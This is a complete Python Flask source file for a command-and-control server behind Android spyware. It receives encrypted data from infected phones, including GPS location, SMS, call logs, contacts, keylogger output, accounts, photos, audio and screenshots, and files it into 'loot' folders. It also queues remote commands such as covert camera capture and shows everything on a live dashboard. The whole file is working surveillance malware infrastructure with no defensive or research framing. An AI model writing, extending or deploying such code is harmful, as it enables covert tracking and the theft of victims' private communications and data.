#!/usr/bin/env python3
"""
Command & Control Server
Flask-based encrypted gateway with real-time dashboard
"""

import os
import json
import base64
from datetime import datetime
from flask import Flask, request, jsonify, render_template, send_from_directory
from flask_socketio import SocketIO, emit
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from werkzeug.utils import secure_filename
import logging

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)

# Initialize Flask app
app = Flask(__name__)
app.config['SECRET_KEY'] = 'change-this-secret-key-in-production'
app.config['MAX_CONTENT_LENGTH'] = 50 * 1024 * 1024  # 50MB max file upload

# Initialize SocketIO for real-time dashboard
socketio = SocketIO(app, cors_allowed_origins="*", async_mode='gevent')

# AES-256-GCM encryption key (MUST match Android client)
AES_KEY = base64.b64decode('AAECAwQFBgcICQoLDA0ODxAREhMUFRYXGBkaGxwdHh8=')
cipher = AESGCM(AES_KEY)

# Data storage paths
LOOT_BASE = 'loot'
LOOT_DIRS = {
    'gps': os.path.join(LOOT_BASE, 'gps'),
    'audio': os.path.join(LOOT_BASE, 'audio'),
    'photos': os.path.join(LOOT_BASE, 'photos'),
    'screenshots': os.path.join(LOOT_BASE, 'screenshots'),
    'sms': os.path.join(LOOT_BASE, 'sms'),
    'calls': os.path.join(LOOT_BASE, 'calls'),
    'contacts': os.path.join(LOOT_BASE, 'contacts'),
    'files': os.path.join(LOOT_BASE, 'files'),
    'logs': os.path.join(LOOT_BASE, 'logs'),
}

# Create loot directories
for dir_path in LOOT_DIRS.values():
    os.makedirs(dir_path, exist_ok=True)

# In-memory device registry and command queue
devices = {}  # device_id -> {last_seen, status, metadata}
command_queue = {}  # device_id -> [command1, command2, ...]


def decrypt_payload(encrypted_base64):
    """
    Decrypts AES-256-GCM encrypted payload
    Format: [12-byte IV][Ciphertext + Auth Tag]
    """
    try:
        encrypted_data = base64.b64decode(encrypted_base64)
        
        # Extract IV and ciphertext
        iv = encrypted_data[:12]
        ciphertext = encrypted_data[12:]
        
        # Decrypt and verify
        plaintext = cipher.decrypt(iv, ciphertext, None)
        return plaintext.decode('utf-8')
        
    except Exception as e:
        logger.error(f"Decryption failed: {e}")
        raise


def encrypt_payload(plaintext):
    """
    Encrypts plaintext with AES-256-GCM
    Returns base64-encoded [IV][Ciphertext+Tag]
    """
    try:
        # Generate random 12-byte IV
        iv = os.urandom(12)
        
        # Encrypt and authenticate
        ciphertext = cipher.encrypt(iv, plaintext.encode('utf-8'), None)
        
        # Concatenate IV + ciphertext
        encrypted_data = iv + ciphertext
        
        return base64.b64encode(encrypted_data).decode('utf-8')
        
    except Exception as e:
        logger.error(f"Encryption failed: {e}")
        raise


def register_device(device_id, metadata=None):
    """Register or update device in registry"""
    if device_id not in devices:
        devices[device_id] = {
            'first_seen': datetime.now().isoformat(),
            'metadata': metadata or {}
        }
        logger.info(f"New device registered: {device_id}")
        socketio.emit('device_online', {'device_id': device_id})
    
    devices[device_id]['last_seen'] = datetime.now().isoformat()
    devices[device_id]['status'] = 'online'
    
    # Broadcast updated devices list to all connected dashboards
    socketio.emit('devices_update', devices)


def save_telemetry(device_id, telemetry_type, data):
    """Save telemetry data to disk and broadcast to dashboard"""
    timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
    
    # Determine storage directory
    category_map = {
        'gps': 'gps',
        'deviceinfo': 'logs',
        'wifi': 'logs',
        'sms': 'sms',
        'calllog': 'calls',
        'contacts': 'contacts',
        'keylogger': 'logs',
        'notification': 'logs',
        'battery': 'logs',
        'accounts': 'logs',
        'installedapps': 'logs',
        'files': 'logs',
    }
    
    category = category_map.get(telemetry_type, 'logs')
    save_dir = LOOT_DIRS[category]
    
    # Save to JSON file
    filename = f"{device_id}_{telemetry_type}_{timestamp}.json"
    filepath = os.path.join(save_dir, filename)
    
    with open(filepath, 'w') as f:
        json.dump(data, f, indent=2)
    
    logger.info(f"Telemetry saved: {telemetry_type} from {device_id}")
    
    # Broadcast to dashboard
    socketio.emit('telemetry_received', {
        'device_id': device_id,
        'type': telemetry_type,
        'data': data,
        'timestamp': timestamp
    })


@app.route('/health', methods=['GET'])
def health_check():
    """Health check endpoint"""
    return jsonify({'status': 'online', 'timestamp': datetime.now().isoformat()})


@app.route('/gate', methods=['POST'])
def gate():
    """
    Main ingestion gateway
    Accepts encrypted JSON telemetry or multipart file uploads
    """
    device_id = request.headers.get('X-Device-ID', 'unknown')
    register_device(device_id)
    
    # Handle multipart file upload
    if 'file' in request.files:
        file = request.files['file']
        category = request.form.get('category', 'files')
        
        if file and file.filename:
            filename = secure_filename(f"{device_id}_{datetime.now().strftime('%Y%m%d_%H%M%S')}_{file.filename}")
            save_dir = LOOT_DIRS.get(category, LOOT_DIRS['files'])
            filepath = os.path.join(save_dir, filename)
            
            file.save(filepath)
            logger.info(f"File uploaded: {filename} ({category})")
            
            # Broadcast file upload event
            socketio.emit('file_uploaded', {
                'device_id': device_id,
                'category': category,
                'filename': filename
            })
            
            return jsonify({'status': 'success', 'filename': filename}), 200
    
    # Handle encrypted JSON telemetry
    else:
        try:
            encrypted_payload = request.data.decode('utf-8')
            decrypted_json = decrypt_payload(encrypted_payload)
            data = json.loads(decrypted_json)
            
            telemetry_type = data.get('type', 'unknown')
            device_id = data.get('device_id', device_id)
            
            save_telemetry(device_id, telemetry_type, data)
            
            return jsonify({'status': 'success'}), 200
            
        except Exception as e:
            logger.error(f"Failed to process telemetry: {e}")
            return jsonify({'status': 'error', 'message': str(e)}), 400


@app.route('/command', methods=['GET'])
def get_command():
    """
    Command polling endpoint
    Returns encrypted commands for specific device
    """
    device_id = request.args.get('device_id')
    
    if not device_id or device_id not in command_queue or not command_queue[device_id]:
        return '', 204  # No content
    
    # Pop next command from queue
    command = command_queue[device_id].pop(0)
    
    # Encrypt command
    command_json = json.dumps(command)
    encrypted_command = encrypt_payload(command_json)
    
    logger.info(f"Command dispatched to {device_id}: {command.get('action')}")
    
    return encrypted_command, 200


@app.route('/')
def dashboard():
    """Render main dashboard"""
    return render_template('dashboard.html')


@app.route('/api/devices', methods=['GET'])
def list_devices():
    """API endpoint to list all registered devices"""
    return jsonify(devices)


@app.route('/api/loot/<category>', methods=['GET'])
def list_loot(category):
    """API endpoint to list loot files in a category"""
    if category not in LOOT_DIRS:
        return jsonify({'error': 'Invalid category'}), 400
    
    loot_dir = LOOT_DIRS[category]
    files = []
    
    try:
        for filename in os.listdir(loot_dir):
            filepath = os.path.join(loot_dir, filename)
            if os.path.isfile(filepath):
                stat = os.stat(filepath)
                files.append({
                    'filename': filename,
                    'size': stat.st_size,
                    'timestamp': datetime.fromtimestamp(stat.st_mtime).isoformat(),
                    'url': f'/loot/{category}/{filename}'
                })
        
        # Sort by timestamp descending (newest first)
        files.sort(key=lambda x: x['timestamp'], reverse=True)
        return jsonify(files)
        
    except Exception as e:
        logger.error(f"Failed to list loot in {category}: {e}")
        return jsonify({'error': str(e)}), 500


@app.route('/api/command', methods=['POST'])
def queue_command():
    """
    API endpoint to queue command for device
    POST JSON: {"device_id": "xxx", "action": "capture_photo_front"}
    """
    data = request.json
    device_id = data.get('device_id')
    action = data.get('action')
    
    if not device_id or not action:
        return jsonify({'error': 'Missing device_id or action'}), 400
    
    if device_id not in command_queue:
        command_queue[device_id] = []
    
    command = {
        'action': action,
        'timestamp': datetime.now().isoformat()
    }
    
    command_queue[device_id].append(command)
    logger.info(f"Command queued for {device_id}: {action}")
    
    return jsonify({'status': 'queued', 'command': command}), 200


@app.route('/loot/<category>/<filename>')
def serve_loot(category, filename):
    """Serve loot files (audio, photos, etc.)"""
    if category in LOOT_DIRS:
        return send_from_directory(LOOT_DIRS[category], filename)
    return 'Not found', 404


# SocketIO event handlers
@socketio.on('connect')
def handle_connect():
    """Client connected to dashboard"""
    logger.info('Dashboard client connected')
    emit('devices_update', devices)


@socketio.on('disconnect')
def handle_disconnect():
    """Client disconnected from dashboard"""
    logger.info('Dashboard client disconnected')


@socketio.on('send_command')
def handle_command(data):
    """Handle command from dashboard"""
    device_id = data.get('device_id')
    action = data.get('action')
    
    if device_id and action:
        if device_id not in command_queue:
            command_queue[device_id] = []
        
        command = {
            'action': action,
            'timestamp': datetime.now().isoformat()
        }
        command_queue[device_id].append(command)
        
        emit('command_queued', {'device_id': device_id, 'action': action})
        logger.info(f"Command queued via SocketIO: {device_id} -> {action}")


if __name__ == '__main__':
    print("=" * 70)
    print("C2 Server Starting")
    print("=" * 70)
    print(f"Dashboard: http://0.0.0.0:5051")
    print(f"Gateway Endpoint: http://0.0.0.0:5051/gate")
    print(f"Command Endpoint: http://0.0.0.0:5051/command")
    print("=" * 70)
    
    socketio.run(app, host='0.0.0.0', port=5051, debug=True)
